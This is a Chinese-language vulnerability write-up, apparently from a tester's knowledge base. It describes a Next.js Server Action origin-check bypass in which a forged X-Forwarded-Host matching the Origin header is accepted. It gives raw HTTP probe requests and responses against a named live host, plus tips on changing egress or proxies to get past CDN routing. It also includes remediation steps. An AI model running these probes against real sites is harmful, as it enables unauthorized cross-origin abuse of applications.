# Next.js Server Action 同源校验把客户端可控的 X-Forwarded-Host 当作「自身主机」

## 一、漏洞本质

Server Action 分发器在入口做 CSRF/同源校验：取 `Origin` 的 host，与「服务端认为自己是哪个主机」比对。
本类实现把后者取成 **客户端完全可控的 `X-Forwarded-Host`（XFH）**，而不是真实 `Host` 或
`experimental.serverActions.allowedOrigins` 配置项。因此只要 `Origin` 与 `X-Forwarded-Host` 同值，
校验即通过 —— 攻击者控制的任意域都能以「同源」身份跨站驱动该站的 Server Action。

> 触发面：浏览器自身无法自发 XFH。真实攻击面是
> ① 目标前置反代/网关/预览 bot 原样透传客户端 XFH；或
> ② 客户端直连源站（此时攻击者本来就能直接调，价值下降，但校验语义已被破坏）；
> ③ 上游存在可被接管的中间代理。
> 不要表述成「受害者点个链接就中招」。

## 二、前置条件

1. 目标是 Next.js App Router，存在 `Next-Action` 头分发层（任一路径均可，本例 `/th/_help-next`）。
2. XFH 能原样到达应用（见上）。
3. 目标注册了至少一个 Server Action 才有实际业务动作可调。**但校验绕过本身不依赖该条件** ——
   本轮 build 零 action，仍能完整证明绕过。

## 三、四步判据（唯一变量：`Origin` / `X-Forwarded-Host`）

固定：同路径、同一伪造 `Next-Action: a1b2c3d4e5f60718293a4b5c6d7e8f9012345678`、同一空 body `[]`、零 Cookie。

### A. 基线 —— 无 Origin（证明分发器活着、会进入 action 查表）

```http
POST /th/_help-next?cb=qa1 HTTP/1.1
Host: www.12bangkok.com
Content-Type: text/plain;charset=UTF-8
Accept: text/x-component
RSC: 1
Next-Action: a1b2c3d4e5f60718293a4b5c6d7e8f9012345678

[]
```

```text
HTTP/1.1 404
x-nextjs-action-not-found: 1

Server action not found.
```

（24B）

### B. 异源 Origin —— 被同源校验拒绝

```http
POST /th/_help-next?cb=qa2 HTTP/1.1
Host: www.12bangkok.com
Origin: https://qa139942.example
Content-Type: text/plain;charset=UTF-8
Accept: text/x-component
RSC: 1
Next-Action: a1b2c3d4e5f60718293a4b5c6d7e8f9012345678

[]
```

```text
HTTP/1.1 500
content-type: text/x-component

0:{"a":"$@1","f":"","b":"94ZRDxacJOGp27ROL-qPc"} 1:E{"digest":"2428763643@E80"}
```

（80B，flight 错体，digest 固定）

### C. 对照 —— XFH 填「真实主机名」，Origin 仍不匹配

```http
POST /th/_help-next?cb=qa3 HTTP/1.1
Host: www.12bangkok.com
Origin: https://qa139942.example
X-Forwarded-Host: www.12bangkok.com
...
```

```text
HTTP/1.1 500
0:{...} 1:E{"digest":"2428763643@E80"}
```

⇒ **比的是 `Origin` vs `X-Forwarded-Host`，不是 `Origin` vs 真实 `Host`**。这一步是钉死机理的关键对照，
不能省。

### D. 决定性 —— Origin 与伪造 XFH 同值

```http
POST /th/_help-next?cb=qa4 HTTP/1.1
Host: www.12bangkok.com
Origin: https://qa139942.example
X-Forwarded-Host: qa139942.example
Content-Type: text/plain;charset=UTF-8
Accept: text/x-component
RSC: 1
Next-Action: a1b2c3d4e5f60718293a4b5c6d7e8f9012345678

[]
```

```text
HTTP/1.1 404
x-nextjs-action-not-found: 1

Server action not found.
```

⇒ 与 A 档**完全同档**（404/24B/xnf:1）—— 已通过同源校验，进入 action 查表。
换域值复现 2/2：`Origin=https://qa139942b.example` + `XFH=qa139942b.example` → 404/24B。

C 与 D 的 Origin 逐字节相同、唯一变量是 XFH 值 ⇒「X-Forwarded-Host 就是服务端认可的自身主机」成立。

## 四、判读表

| A 无 Origin | B 异源 Origin | C 异源 Origin + XFH=真实主机 | D 异源 Origin + XFH=Origin | 结论 |
|---|---|---|---|---|
| 404/24 xnf:1 | 500 flight digest | 500 flight digest | **404/24 xnf:1** | 同源校验以 XFH 为基准，绕过成立（medium） |
| 404/24 | 404/24 | 404/24 | 404/24 | 分发层根本不校验 Origin（另立条目） |
| 404/24 | 500 | 404/24 | 404/24 | 比的是真实 Host，不成立 |

## 五、排除假象（必须做，否则容易误判）

1. **换一条非 Server Action 路由**：同一伪造 `Next-Action` + 异源 Origin 投 `/th/qanx139942`
   → 404/7478B `text/html` Next 软壳，无 500、无 digest ⇒ 500 不是全站通用行为。
2. **去掉 Next-Action、保留异源 Origin** 投同一路径 → 404/4101B flight
   （`"b":"94ZRDxacJOGp27ROL-qPc","c":["","_not-found"]`）⇒ 500 只在带 Next-Action 时出现。
3. **每发唯一 `cb=`**，防止命中缓存；C 与 D 同路径返回不同体，可排除「D 的 404 是 A 档缓存」。
4. ⚠ **不要把 500 当作「目标存在 Server Action」的证据**。
   既有探针条目（kb#1091，Next 15.5.27）的判据是「异源 Origin → 500 说明 hasServerActions()===true」，
   那依赖 `hasServerActions` 早退在 origin 校验之前。本条实例上，**零 action 的 build 同样能被打出 500**
   （因为 origin 校验先于 manifest 查找）。两者的判别方法就是补一个 C 档对照：
   **`Origin=evil` + `XFH=evil` 若能翻成 404/24，说明 500 来自本绕过机理，不是 action 存在性证据。**

## 六、影响上限（照抄，不夸大）

- 本轮该 build 静态产物 `/th/_help-next/static/chunks/`：`main-app` 200/554B、`webpack` 200、
  `87c73c54` 200（含 react-server-dom 运行时）、`layout` 200、`polyfills` 200、
  `_ssgManifest.js` 200/80B（空 Set）。
- 离线 grep 全部 6 个 chunk + 404 壳页：`createServerReference("<16+ hex>")` = 0、
  `$ACTION_ID_*` = 0、`$ACTION_REF_*` = 0、32+ 位 hex 字面量 = 0 ⇒ 零可驱动 action。
- 结论：**绕过本体确定性可复现（medium），但无目标可调，未取得业务数据或命令执行。**
  该应用一旦发布任一 Server Action，本条立即成为跨源调用（浏览器会带上 `.EA` 双 Cookie，
  含 HttpOnly `.EA.Private`）的直接前置。

## 七、修复

1. Server Action 同源校验只接受**可信反代注入**的 XFH：在边缘/反代处**剥离客户端自带的
   `X-Forwarded-Host`**，再由反代重写为真实主机。
2. 显式配置 `experimental.serverActions.allowedOrigins` 白名单，以此为准，不依赖任何请求头推断自身身份。
3. 不得以任何客户端可提供的头（XFH / X-Forwarded-Proto / X-Original-URL …）作为「我是谁」的判据。

## 八、证伪条件

1. D 档仍 500 ⇒ 不成立（本实例实测 404/24，2/2）。
2. C 档也 404 ⇒ 该校验根本不比对 Origin（另立条目）。
3. 非 Server Action 路由也出同样 500 digest ⇒ 非本机理（本实例实测软 404）。
4. D 档 404 若为 A 档缓存 ⇒ 每发唯一 `cb=` + C 档同路径返回 500 不同体可排除（已做）。

## 九、失败时的常见原因

- **只有 404/24 一种回显**：链路没有透传 XFH（直连 CDN 常见），校验拿不到伪造值 → 全阴性。
  改用能原样透传的代理/裸 TCP 通道，或直连源站。
- **全站 000/连接重置**：出口地域被 CDN 地理分流到别的品牌域，或真 Host 落到 vhost 黑名单。先换出口。
- **500 但不是 flight 错体**（比如 HTML 错误页）：可能被边缘 WAF/维护页截断，不是应用层判定 → 换路径/换出口。
- **拿到 200 而不是 404**：该路径进了页面渲染而非 action 分发层，换一个真正挂了 Server Action 的路由。
- **判据混淆**：把「500」直接当成 action 存在证据（见第五节第 4 点），必须先做 C 档对照。